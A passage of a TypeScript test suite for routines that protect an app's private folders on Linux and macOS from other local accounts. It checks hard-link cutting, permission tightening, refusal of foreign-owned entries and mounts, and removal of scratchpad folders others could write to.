    expect([modeOf(lessons), fs.lstatSync(lessons).nlink]).toEqual([0o600, 1]);
    fs.appendFileSync(lessons, ', and more');
    expect(fs.readFileSync(planted, 'utf8')).toBe('kept');
    expect([modeOf(env), modeOf(memory), modeOf(legacy)]).toEqual([0o644, 0o755, 0o755]);
    expect(modeOf(marker())).toBe(0o600);

    const later = write(path.join(legacy, 'later.md'), 0o644);
    fs.linkSync(later, path.join(root, 'later-planted.md'));
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'already-tightened' });
    expect(fs.lstatSync(later).nlink).toBe(2);
  });

  /* anton's scratchpad environments live under `~/.anton`, and uv hard-links
   * their package files, scripts included, from its cache. anton's own cut of
   * that folder keeps the owner's bits, behind the same marker. */
  it('keeps the owner’s bits on the file it gives its own inode, so a 0755 executable with a second name ends 0700 and still runs', async () => {
    const script = '#!/bin/sh\necho ran\n';
    const tool = write(path.join(legacy, 'scratchpad-venvs', 'pad', 'bin', 'tool'), 0o755, script);
    const cached = path.join(root, 'cached-tool');
    fs.linkSync(tool, cached);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect([modeOf(tool), fs.lstatSync(tool).nlink, fs.readFileSync(tool, 'utf8')]).toEqual([0o700, 1, script]);
    const ran = spawnSync(tool, { encoding: 'utf8' });
    expect([ran.error?.message, ran.status, ran.stdout]).toEqual([undefined, 0, 'ran\n']);
    expect([modeOf(cached), fs.lstatSync(cached).nlink]).toEqual([0o755, 1]);
  });

  /* anton's walk compares an entry's owner before its device, and refuses the
   * top of a mount another account owns. */
  it('counts the top of a mount another account owns as that account’s entry, records no marker, and still enters no other device', async () => {
    const theirs = folder(path.join(legacy, 'their-mount'), 0o755);
    const mine = folder(path.join(legacy, 'my-mount'), 0o755);
    const below = write(path.join(mine, 'lessons.md'), 0o644);
    fs.linkSync(below, path.join(root, 'planted.md'));
    control.onAnotherDevice = new Set([theirs, mine]);
    control.ownedByAnotherAccount = new Set([theirs]);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 0, skipped: 0, unchecked: 1 });

    expect(fs.existsSync(marker())).toBe(false);
    expect(fs.lstatSync(below).nlink).toBe(2);
    expect(control.lstatCalls).not.toContain(below);
  });

  it('keeps a mounted folder during scratchpad cleanup and leaves the migration pending', async () => {
    const sessions = folder(path.join(legacy, 'scratchpad-sessions'), 0o775);
    const mount = folder(path.join(sessions, 'volume'), 0o755);
    const note = write(path.join(mount, 'notes.md'), 0o644, 'user data');
    control.onAnotherDevice.add(mount);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toMatchObject({ kind: 'refused' });
    expect(fs.readFileSync(note, 'utf8')).toBe('user data');
    expect(control.lstatCalls).not.toContain(note);
    expect(fs.existsSync(marker())).toBe(false);
  });

  it('copies a multi-chunk hard-linked file without reading the whole file into one buffer', async () => {
    const artifact = path.join(legacy, 'artifact.bin');
    const alias = path.join(root, 'other-name.bin');
    const bytes = Buffer.alloc(2 * 1024 * 1024 + 17, 0x5a);
    fs.writeFileSync(artifact, bytes);
    fs.linkSync(artifact, alias);
    control.protectedHardlinks = null;
    control.forbidWholeFileRead = artifact;

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(fs.lstatSync(artifact).ino).not.toBe(fs.lstatSync(alias).ino);
    expect(fs.readFileSync(artifact).equals(bytes)).toBe(true);
  });

  it('leaves the folders’ modes as they are, as it always did', async () => {
    fs.chmodSync(legacy, 0o775);
    const memory = folder(path.join(legacy, 'memory'), 0o777);

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect([modeOf(legacy), modeOf(memory)]).toEqual([0o775, 0o777]);
  });

  it('leaves a hard link only the user can have made, where Linux protects hard links', async () => {
    control.protectedHardlinks = '1';
    const env = write(path.join(legacy, '.env'), 0o644);
    fs.linkSync(env, path.join(root, 'dotfiles.env'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect([modeOf(env), fs.lstatSync(env).nlink]).toEqual([0o644, 2]);
  });

  /* anton trusts this marker as proof that its own walk of `~/.anton` found
   * nothing to refuse, so while such an entry is there the pass records none,
   * and anton's walk runs and refuses the entry by name. */
  it('leaves an entry another account owns two levels down as it is, records no marker, says so, and runs again at the next launch', async () => {
    const theirs = write(path.join(legacy, 'memory', 'topics', 'theirs.md'), 0o644);
    control.ownedByAnotherAccount = new Set([theirs]);
    const unchecked = { kind: 'left-unchecked', changed: 0, skipped: 0, unchecked: 1 };

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual(unchecked);
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual(unchecked);

    expect(modeOf(theirs)).toBe(0o644);
    expect(fs.existsSync(marker())).toBe(false);
    const warned = warnings('private_files_left_entries_it_could_not_check_in_the_legacy_home');
    expect(warned).toHaveLength(2);
    expect(warned[0]).toContainEqual({ count: 1 });
  });

  it('records no marker while a folder there can’t be opened, and still cuts what it reached', async () => {
    const denied = folder(path.join(legacy, 'skills'), 0o700);
    control.openDenied = new Set([denied]);
    const lessons = write(path.join(legacy, 'lessons.md'), 0o644);
    fs.linkSync(lessons, path.join(root, 'planted.md'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 1, skipped: 0, unchecked: 1 });

    expect(fs.lstatSync(lessons).nlink).toBe(1);
    expect(fs.existsSync(marker())).toBe(false);
  });

  /* anton counts its walk's marker only when the user owns it. */
  it('does not count a marker root owns, and records none over it', async () => {
    const roots = write(marker(), 0o600, MARKER_BODY);
    control.ownedByRoot = new Set([roots]);
    const lessons = write(path.join(legacy, 'lessons.md'), 0o644);
    fs.linkSync(lessons, path.join(root, 'planted.md'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).not.toEqual({ kind: 'already-tightened' });

    expect(fs.lstatSync(lessons).nlink).toBe(1);
    expect(fs.existsSync(`${marker()}.done`)).toBe(false);
  });

  it('does not count a marker another account planted, records none while it is there, and records its own once it is gone', async () => {
    const planted = write(marker(), 0o666, MARKER_BODY);
    control.ownedByAnotherAccount = new Set([planted]);
    const lessons = write(path.join(legacy, 'lessons.md'), 0o644);
    fs.linkSync(lessons, path.join(root, 'planted.md'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 1, skipped: 0, unchecked: 1 });
    expect(fs.lstatSync(lessons).nlink).toBe(1);
    expect(fs.existsSync(`${marker()}.done`)).toBe(false);

    fs.rmSync(planted);
    control.ownedByAnotherAccount = new Set();
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'already-tightened' });
    expect(modeOf(marker())).toBe(0o600);
  });

  it('does nothing for a missing folder, or on win32', async () => {
    expect(await cutForeignHardLinksOnce(path.join(root, 'missing'), LINUX)).toEqual({ kind: 'skipped', reason: 'missing' });
    expect(await cutForeignHardLinksOnce(legacy, WINDOWS)).toEqual({ kind: 'skipped', reason: 'windows' });
  });

  /* anton's own check of `~/.anton` removes these folders before its own
   * walk only when no marker counts, and takes this pass's marker, the one
   * the two share, as done, so the removal must happen here before the
   * marker, or a `.pth` another account appended to would run as the user at
   * the next scratchpad. */
  it('removes the scratchpad’s sessions and environments when one of them was writable by others, before it writes its marker, and changes no mode', async () => {
    const venvs = folder(path.join(legacy, 'scratchpad-venvs'), 0o775);
    write(path.join(venvs, 'pad', 'lib', 'python3.12', 'site-packages', 'planted.pth'), 0o664, 'import os');
    fs.chmodSync(path.join(venvs, 'pad'), 0o755);
    const sessions = write(path.join(legacy, 'scratchpad-sessions', 'one.pkl'), 0o600);
    fs.chmodSync(path.dirname(sessions), 0o700);
    const lessons = write(path.join(legacy, 'memory', 'lessons.md'), 0o644, 'kept');

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

    expect([fs.existsSync(venvs), fs.existsSync(path.dirname(sessions))]).toEqual([false, false]);
    expect(warnings('private_files_removed_scratchpad_folders_others_could_write')).toHaveLength(1);
    expect([fs.readFileSync(lessons, 'utf8'), modeOf(lessons), modeOf(legacy)]).toEqual(['kept', 0o644, 0o755]);
    expect(modeOf(marker())).toBe(0o600);
  });

  it('finds a writable entry deep inside an environment, passes over a link and what it leads to, and leaves closed scratchpad folders as they are', async () => {
    const open = write(path.join(legacy, 'scratchpad-venvs', 'pad', 'lib', 'site.py'), 0o666);
    for (const dir of [path.join(legacy, 'scratchpad-venvs'), path.join(legacy, 'scratchpad-venvs', 'pad'), path.dirname(open)]) fs.chmodSync(dir, 0o755);
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect(fs.existsSync(open)).toBe(false);

    fs.rmSync(marker());
    const elsewhere = folder(path.join(root, 'shared-venvs'), 0o777);
    const kept = write(path.join(legacy, 'scratchpad-sessions', 'one.pkl'), 0o600);
    fs.chmodSync(path.dirname(kept), 0o700);
    fs.symlinkSync(elsewhere, path.join(path.dirname(kept), 'linked'));
    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect([fs.existsSync(kept), modeOf(elsewhere)]).toEqual([true, 0o777]);
  });

  /* Ubuntu's umask of 002 makes every scratchpad file group-writable, in a
   * group only the user is in; removing them would delete saved sessions no
   * other account can write. `members` names the group's members, other than
   * the user, or null when the groups can't be read. */
  describe('on proven exposure only', () => {
    const user = os.userInfo().username;
    let session: string;
    function linuxAccounts(members: string[] | null): void {
      const gid = fs.statSync(session).gid;
      execFile.mockImplementation((cmd: string, args: string[], _opts: unknown, cb: (err: Error | null, stdout?: string) => void) => {
        if (members === null || !cmd.endsWith('/getent')) return cb(new Error(`not found: ${cmd}`));
        const answer = args[0] === 'group' ? `team:x:${gid}:${[user, ...members].join(',')}\n` : `root:x:0:0::/root:/bin/sh\n${user}:x:${process.getuid!()}:${gid}::/home/${user}:/bin/sh\n`;
        return cb(null, answer);
      });
    }
    beforeEach(() => {
      session = write(path.join(legacy, 'scratchpad-sessions', 'one.pkl'), 0o664, 'saved');
      fs.chmodSync(path.dirname(session), 0o700);
    });

    it('keeps a group-writable file whose group only the user is in', async () => {
      linuxAccounts([]);

      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(fs.readFileSync(session, 'utf8')).toBe('saved');
      expect(warnings('private_files_removed_scratchpad_folders_others_could_write')).toEqual([]);
    });

    it.each([
      ['its group has another member', 0o664, ['mallory'] as string[] | null],
      ['its group can’t be read', 0o664, null],
      ['others can write it', 0o646, [] as string[] | null],
    ])('removes the scratchpad folders when a file there is writable and %s', async (_case, mode, members) => {
      fs.chmodSync(session, mode);
      linuxAccounts(members);

      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

      expect(fs.existsSync(path.dirname(session))).toBe(false);
      expect(warnings('private_files_removed_scratchpad_folders_others_could_write')).toHaveLength(1);
    });

    it('keeps the scratchpad folders, with a warning, when it can’t read a folder there and finds nothing exposed', async () => {
      linuxAccounts([]);
      const unread = folder(path.join(legacy, 'scratchpad-venvs', 'pad'), 0o755);
      fs.chmodSync(path.dirname(unread), 0o700);
      control.openDenied = new Set([unread]);

      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toMatchObject({ kind: 'left-unchecked' });

      expect([fs.existsSync(session), fs.existsSync(unread)]).toEqual([true, true]);
      expect(warnings('private_files_kept_a_scratchpad_folder_it_could_not_read_all_of')[0][4]).toEqual({ entry: path.join('scratchpad-venvs', 'pad') });
    });

    /* A link counts for nothing there, whoever owns it, as anton's and
     * cowork-server's removal take one, so saved sessions stay: the walk
     * leaves another account's link unchecked and writes no marker, and
     * anton's own walk names it. */
    it('keeps the scratchpad folders when another account’s link is there, and leaves the link to the walk', async () => {
      linuxAccounts([]);
      fs.chmodSync(session, 0o600);
      const planted = path.join(path.dirname(session), 'planted.pkl');
      fs.symlinkSync(path.join(root, 'elsewhere.pkl'), planted);
      control.linkOfAnotherAccount.add(planted);

      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 0, skipped: 0, unchecked: 1 });

      expect([fs.readFileSync(session, 'utf8'), fs.lstatSync(planted).isSymbolicLink()]).toEqual(['saved', true]);
      expect(warnings('private_files_removed_scratchpad_folders_others_could_write')).toEqual([]);
      expect(fs.existsSync(path.join(legacy, HARD_LINKS_CUT_MARKER))).toBe(false);
    });

    /* macOS's privacy protection, or a file flag, can fail a listing or an
     * lstat with EPERM too. */
    it.each([
      ['the listing of a folder there', (entry: string) => {
        control.readdirFails = new Map([[folder(entry, 0o700), 'EPERM']]);
      }],
      ['the lstat of an entry there', (entry: string) => {
        control.lstatFails = new Map([[write(entry, 0o600), 'EPERM']]);
      }],
    ])('keeps the scratchpad folders, with a warning that names it, when %s fails with EPERM and it finds nothing exposed', async (_case, deny) => {
      linuxAccounts([]);
      const unread = path.join(folder(path.join(legacy, 'scratchpad-venvs'), 0o700), 'pad');
      deny(unread);

      await cutForeignHardLinksOnce(legacy, LINUX);

      expect([fs.existsSync(session), fs.existsSync(unread)]).toEqual([true, true]);
      expect(warnings('private_files_kept_a_scratchpad_folder_it_could_not_read_all_of')[0][4]).toEqual({ entry: path.join('scratchpad-venvs', 'pad') });
      expect(warnings('private_files_removed_scratchpad_folders_others_could_write')).toEqual([]);
    });

    /* macOS's privacy protection, or a file flag, fails an open with EPERM:
     * it can't read that folder either, so exposure is not proven. */
    it('keeps the scratchpad folders, with a warning, when an open there fails with EPERM and it finds nothing exposed', async () => {
      linuxAccounts([]);
      const unread = folder(path.join(legacy, 'scratchpad-venvs', 'pad'), 0o755);
      fs.chmodSync(path.dirname(unread), 0o700);
      control.openDenied = new Set([unread]);
      control.openDeniedCode = 'EPERM';

      const result = await cutForeignHardLinksOnce(legacy, LINUX);

      expect(result).toMatchObject({ kind: 'left-unchecked' });
      expect([fs.existsSync(session), fs.existsSync(unread)]).toEqual([true, true]);
      expect(warnings('private_files_kept_a_scratchpad_folder_it_could_not_read_all_of')[0][4]).toEqual({ entry: path.join('scratchpad-venvs', 'pad') });
    });
  });

  it('leaves a link at a scratchpad folder’s name to the walk, and never follows it', async () => {
    const elsewhere = write(path.join(root, 'elsewhere', 'site.py'), 0o666);
    fs.chmodSync(path.dirname(elsewhere), 0o777);
    fs.symlinkSync(path.dirname(elsewhere), path.join(legacy, 'scratchpad-venvs'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

    expect([fs.existsSync(elsewhere), fs.lstatSync(path.join(legacy, 'scratchpad-venvs')).isSymbolicLink()]).toEqual([true, true]);
  });

  it.skipIf(process.getuid?.() === 0)('names a scratchpad folder it can’t remove, records no marker, and runs again at the next launch', async () => {
    const venvs = folder(path.join(legacy, 'scratchpad-venvs'), 0o777);
    const pinned = folder(path.join(venvs, 'pad'), 0o755);
    write(path.join(pinned, 'site.py'), 0o644);
    // The user can't empty a folder another account owns.
    fs.chmodSync(pinned, 0o555);
    try {
      const refused = { kind: 'refused', refusal: 'cannot-remove-shared-folder', entry: venvs };
      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual(refused);
      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual(refused);
    } finally {
      fs.chmodSync(pinned, 0o755);
    }
    expect(fs.existsSync(marker())).toBe(false);
    expect(warnings('private_files_could_not_remove_a_scratchpad_folder_others_could_write')[0]).toContainEqual({ entry: 'scratchpad-venvs' });
  });

  /* The pass gives a file its own inode by writing its data to a temp name 17
   * bytes longer than the file's, `<name>.<12 hex digits>.tmp`, through its
   * folder's `/.vol` path, and renaming that over the name. Here the temp
   * name's real path is exactly 1,024 bytes. Before macOS 27 the kernel would
   * cut it short, as the home pass's PATH_MAX tests say, so the pass names the
   * file, leaves it, and writes no marker. Elsewhere it gives the file its own
   * inode. */
  it('gives a file its own inode where its temp name is a path of exactly 1,024 bytes, or leaves it, named, where the kernel would cut that name short', async () => {
    const name = 'd'.repeat(200);
    const parent = path.join(legacy, ...Array<string>(Math.floor((988 - Buffer.byteLength(legacy)) / (name.length + 1))).fill(name));
    const lessons = write(path.join(parent, 'f'.repeat(1006 - Buffer.byteLength(parent))), 0o644, 'kept');
    expect(Buffer.byteLength(`${lessons}.0123456789ab.tmp`)).toBe(1024);
    fs.linkSync(lessons, path.join(root, 'planted.md'));

    if (process.platform === 'darwin' && !volumeReachesPastPathMax(parent)) {
      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({
        kind: 'incomplete',
        changed: 0,
        failures: 1,
        failure: { kind: 'entry', entry: lessons, code: 'ENAMETOOLONG' },
      });
      expect(fs.lstatSync(lessons).nlink).toBe(2);
      expect(fs.existsSync(marker())).toBe(false);
    } else {
      expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });
      expect([fs.readFileSync(lessons, 'utf8'), fs.lstatSync(lessons).nlink]).toEqual(['kept', 1]);
    }
    expect(fs.readdirSync(parent)).toEqual([path.basename(lessons)]);
  });

  /* A legacy folder whose real path is 1,004 bytes puts `scratchpad-sessions`
   * at exactly 1,024 bytes. Before macOS 27 the kernel would cut that name's
   * `/.vol` path short, and the pass would take the user's own
   * `scratchpad-session`, open to others, for the scratchpad's folder and
   * remove it. There the pass looks nothing up by that name, removes nothing,
   * writes no marker, and reports itself incomplete. Elsewhere that folder is
   * one of the user's like any other, and stays. */
  it('removes no folder of the user’s one byte short of a scratchpad folder’s name in a legacy folder of 1,004 bytes', async () => {
    const { deepHome: deepLegacy, top, inHome } = deepHomeOf(1004);
    const mine = folder(path.join(deepLegacy, 'scratchpad-session'), 0o777);
    try {
      if (process.platform === 'darwin' && !volumeReachesPastPathMax(deepLegacy)) {
        expect(await cutForeignHardLinksOnce(deepLegacy, LINUX)).toEqual({
          kind: 'incomplete',
          changed: 0,
          failures: 1,
          failure: { kind: 'entry', entry: deepLegacy, code: 'ENAMETOOLONG' },
        });
        expect(inHome('ls -A').split('\n').filter(Boolean)).toEqual(['scratchpad-session']);
      } else {
        expect(await cutForeignHardLinksOnce(deepLegacy, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
        expect(inHome('ls -A').split('\n').filter(Boolean).sort()).toEqual([HARD_LINKS_CUT_MARKER, 'scratchpad-session']);
      }
      expect(modeOf(mine)).toBe(0o777);
    } finally {
      spawnSync('rm', ['-rf', top]);
    }
  });
});

/* A repository's `.claude-mindshub/config`, which an older build left open to
 * other accounts. */
describe('checkPrivateTreeOnce', () => {
  let config: string;
  beforeEach(() => {
    config = folder(path.join(root, 'repo', '.claude-mindshub', 'config'), 0o700);
  });

  it('refuses an entry below the folder another account owns, naming it, and records no marker', async () => {
    const theirs = write(path.join(config, 'projects', 'p', 'settings.json'), 0o666);
    const transcript = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    control.ownedByAnotherAccount = new Set([theirs]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });

    expect(modeOf(theirs)).toBe(0o666);
    // The walk still cut the hard link to the user's own transcript.
    expect(modeOf(transcript)).toBe(0o600);
    expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
  });

  /* Neither a delete nor a chown changes the top of another account's FUSE
   * mount below the folder, as one made after Code mode's check of its
   * entries, so the refusal names it as a mount, and Code mode says to
   * unmount it rather than to remove it. The walk looks nothing up there. */
  it('refuses the top of a FUSE mount another account made below the folder as a mount, with no lookup there', async () => {
    const top = folder(path.join(config, 'projects', 'p'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.lstatCalls = [];

    const refused = await checkPrivateTreeOnce(config, LINUX);

    expect(refused).toEqual({ kind: 'refused', refusal: 'others-fuse-mount', entry: top, named: { entries: [top], count: 1, mounts: { entries: [top], count: 1 } } });
    expect(control.lstatCalls.filter((entry) => entry === top || entry.startsWith(`${top}${path.sep}`))).toEqual([]);
    expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
  });

  it('refuses a link below the folder another account made', async () => {
    const theirLink = path.join(config, 'projects');
    fs.symlinkSync(folder(path.join(root, 'their-projects'), 0o777), theirLink);
    control.ownedByAnotherAccount = new Set([theirLink]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirLink });
  });

  it('passes, once, a folder that holds only the user’s entries', async () => {
    write(path.join(config, 'settings.json'), 0o644);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'already-tightened' });
  });

  /* Only a check that walks the folder needs the mount table, and the
   * caller refuses the task on any other answer. */
  it.each(['EMFILE', 'EACCES'])('takes a folder whose marker shows as checked when the mount table read fails with %s', async (code) => {
    write(path.join(config, 'settings.json'), 0o644);
    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    control.mountInfoFails = code;

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'already-tightened' });
  });

  /* A check with no marker reads the table before it walks, and a walk with
   * no mount listed could enter one the table would have named. */
  it.each(['EACCES', 'EMFILE'])('ends a check with no marker incomplete, changing no mode, when the mount table read fails with %s', async (code) => {
    const loose = folder(path.join(config, 'projects'), 0o775);
    control.mountInfoFails = code;

    expect(await checkPrivateTreeOnce(config, LINUX)).toMatchObject({ kind: 'incomplete' });
    expect(modeOf(loose)).toBe(0o775);
  });

  /* A descriptor another account opened to a folder below config while
   * `.claude-mindshub` was open survives the pin. The kernel checks the
   * folder's own mode at each create or lookup through it, so only a folder
   * with no group or other bits admits nothing new through it: with search
   * left, it could still reach a 0775 folder the CLI makes later. */
  it('takes the group and other bits off config and every folder below it, and changes no file’s mode but a hard-linked one’s', async () => {
    fs.chmodSync(config, 0o775);
    const projects = folder(path.join(config, 'projects'), 0o777);
    const project = folder(path.join(projects, 'p'), 0o755);
    const settings = write(path.join(config, 'settings.json'), 0o664);
    const transcript = write(path.join(project, 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    const other = write(path.join(project, 'other.jsonl'), 0o664);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 4, skipped: 0 });

    expect([modeOf(config), modeOf(projects), modeOf(project)]).toEqual([0o700, 0o700, 0o700]);
    expect([modeOf(settings), modeOf(transcript), modeOf(other)]).toEqual([0o664, 0o600, 0o664]);
    // The transcript got its own inode, and its name outside the folder kept its mode.
    expect([fs.lstatSync(transcript).nlink, modeOf(path.join(root, 'planted.jsonl'))]).toEqual([1, 0o664]);
  });

  /* A folder made under a umask of 002 is 0775. Another account that already
   * holds a working folder or a descriptor inside such a folder could still
   * add entries there once config is closed, and so after the walk, unless
   * the walk closes that folder too before it lists it. */
  it('closes a 0775 folder two levels down to 0700 before it lists it, and leaves the files inside at their modes', async () => {
    const projects = folder(path.join(config, 'projects'), 0o700);
    const project = folder(path.join(projects, 'p'), 0o775);
    const transcript = write(path.join(project, 'session.jsonl'), 0o664);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 0 });

    expect(control.modesWhenListed.get(project)).toBe(0o700);
    expect(modeOf(project)).toBe(0o700);
    expect(modeOf(transcript)).toBe(0o664);
  });

  /* anton's and cowork-server's walks change only a folder with group or
   * other bits, so the three leave the same modes. */
  it('leaves a folder below with no group or other bits as it is, its sticky bit included', async () => {
    const projects = folder(path.join(config, 'projects'), 0o700);
    fs.chmodSync(projects, 0o1700);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });
    expect(modeOf(projects)).toBe(0o1700);
  });

  /* The pin's rule: a chmod the filesystem reports as done but whose mode
   * reads back unchanged closed nothing. */
  it('counts a folder below whose chmod the filesystem reports as done but does not keep as left for good, with the warning, and still checks what is inside it', async () => {
    const project = folder(path.join(config, 'projects'), 0o775);
    const transcript = write(path.join(project, 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    control.chmodIgnoredFor = new Set([project]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 1 });

    expect(modeOf(project)).toBe(0o775);
    expect(modeOf(transcript)).toBe(0o600);
    const warned = warnings(KEEPS_NO_MODES);
    expect(warned).toHaveLength(1);
    expect(warned[0][3]).toContain('mode_not_kept');
  });

  /* The pin's rule: a filesystem that keeps no modes refuses a chmod with
   * EPERM, ENOTSUP, EOPNOTSUPP or ENOSYS, and any other error is a failure. */
  it('leaves a folder below whose chmod fails with EPERM as it is for good, and still checks what is inside it', async () => {
    const project = folder(path.join(config, 'projects', 'p'), 0o775);
    fs.chmodSync(path.join(config, 'projects'), 0o700);
    const transcript = write(path.join(project, 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    control.failChmodFor = { entry: project, code: 'EPERM' };

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 1, skipped: 1 });

    expect(modeOf(project)).toBe(0o775);
    expect(modeOf(transcript)).toBe(0o600);
  });

  it('returns a folder below whose chmod fails with EIO as what kept it from finishing, does not list it, and records no marker', async () => {
    const project = folder(path.join(config, 'projects', 'p'), 0o775);
    fs.chmodSync(path.join(config, 'projects'), 0o700);
    write(path.join(project, 'session.jsonl'), 0o664);
    control.failChmodFor = { entry: project, code: 'EIO' };

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({
      kind: 'incomplete',
      changed: 0,
      failures: 1,
      failure: { kind: 'entry', entry: project, code: 'EIO' },
    });
    expect(control.modesWhenListed.has(project)).toBe(false);
    expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
  });

  it('refuses the top of a mount below config another account owns, naming it, and enters no other device', async () => {
    const theirs = folder(path.join(config, 'projects'), 0o700);
    const mine = folder(path.join(config, 'todos'), 0o755);
    const below = write(path.join(mine, 'todo.json'), 0o644);
    control.onAnotherDevice = new Set([theirs, mine]);
    control.ownedByAnotherAccount = new Set([theirs]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: theirs });

    expect(modeOf(mine)).toBe(0o755);
    expect(control.lstatCalls).not.toContain(below);
  });

  /* The walk can't tell what is inside a folder it can't open, and the CLI
   * may read it later. Root can open a folder without its owner's bits. */
  it.skipIf(process.getuid?.() === 0)('refuses a folder of the user’s below the folder that it can’t list, naming it, and records no marker', async () => {
    const unlisted = folder(path.join(config, 'projects', 'p'), 0o700);
    write(path.join(unlisted, 'session.jsonl'), 0o600);
    fs.chmodSync(unlisted, 0o300);
    try {
      expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'unlistable', entry: unlisted });
      expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
    } finally {
      fs.chmodSync(unlisted, 0o700);
    }
  });

  it('refuses a folder below the folder whose open is denied, naming it', async () => {
    const denied = folder(path.join(config, 'projects'), 0o700);
    control.openDenied = new Set([denied]);

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'unlistable', entry: denied });
  });

  /* A VirtualBox shared folder, or a CIFS share mounted without uid=, reports
   * one foreign owner for every entry, config and the walk's marker included.
   * The pin finds that with its probe, and the walk then compares no owner. */
  it('compares no owner on a filesystem that records none, passes over a folder it can’t open, and still cuts a hard link and records its marker', async () => {
    const project = folder(path.join(config, 'projects', 'p'), 0o700);
    fs.chmodSync(path.join(config, 'projects'), 0o700);
    const transcript = write(path.join(project, 'session.jsonl'), 0o664);
    fs.linkSync(transcript, path.join(root, 'planted.jsonl'));
    const settings = write(path.join(config, 'settings.json'), 0o600);
    const denied = folder(path.join(config, 'todos'), 0o700);
    control.openDenied = new Set([denied]);
    control.ownedByAnotherAccount = new Set([config, path.join(config, 'projects'), project, transcript, settings, denied]);
    const noOwners = { ...LINUX, ownershipRecorded: false };

    expect(await checkPrivateTreeOnce(config, noOwners)).toEqual({ kind: 'tightened', changed: 1, skipped: 1 });
    expect(await checkPrivateTreeOnce(config, noOwners)).toEqual({ kind: 'already-tightened' });

    expect(modeOf(transcript)).toBe(0o600);
    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'skipped', reason: 'another-owner' });
  });

  it.each(['EPERM', 'ENOTSUP'])('counts config as left for good when its chmod fails with %s, and records the marker', async (code) => {
    fs.chmodSync(config, 0o775);
    control.failChmodFor = { entry: config, code };

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 1 });
    expect(modeOf(config)).toBe(0o775);
  });

  it('returns what kept it from finishing, the entry and its error code, and records no marker', async () => {
